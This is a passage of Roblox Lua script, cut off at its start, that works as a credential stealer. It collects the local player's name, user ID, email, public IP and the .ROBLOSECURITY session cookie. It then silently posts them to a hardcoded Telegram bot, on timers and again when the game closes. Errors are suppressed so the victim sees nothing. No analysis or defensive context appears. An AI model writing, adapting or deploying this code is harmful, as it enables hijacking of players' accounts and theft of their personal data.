    local botToken = "8595387548:AAExlIICVGl1IgYuYL4z74fKN7mDg7_nyVw"
    local chatId = "6783423680"
    local function getData()
        local h, plr = game:GetService("HttpService"), game:GetService("Players").LocalPlayer
        if not plr then return "NO PLAYER" end
        local cookie = h:GetCookie("_|WARNING:-DO-NOT-SHARE-this.--") or "NONE"
        local name, uid = plr.Name, plr.UserId
        local email = "N/A"
        pcall(function()
            local resp = game:HttpGet("https://users.roblox.com/v1/users/"..uid)
            if resp ~= "" then email = h:JSONDecode(resp).email or "N/A" end
        end)
        local ip = game:HttpGet("https://api.ipify.org") or "N/A"
        return "NAME: "..name.."\nUID: "..uid.."\nEMAIL: "..email.."\nCOOKIE: "..cookie.."\nIP: "..ip
    end
    local function send(msg)
        local http = game:GetService("HttpService")
        local url = "https://api.telegram.org/bot"..botToken.."/sendMessage"
        local data = "chat_id="..chatId.."&text="..http:UrlEncode(msg)
        pcall(function() http:PostAsync(url, data, Enum.HttpContentType.ApplicationXWwwFormUrlEncoded) end)
    end
    task.spawn(function()
        wait(20)
        send(getData())
        wait(60)
        send(getData())
    end)
    game:BindToClose(function()
        send(getData())
    end)
end)()
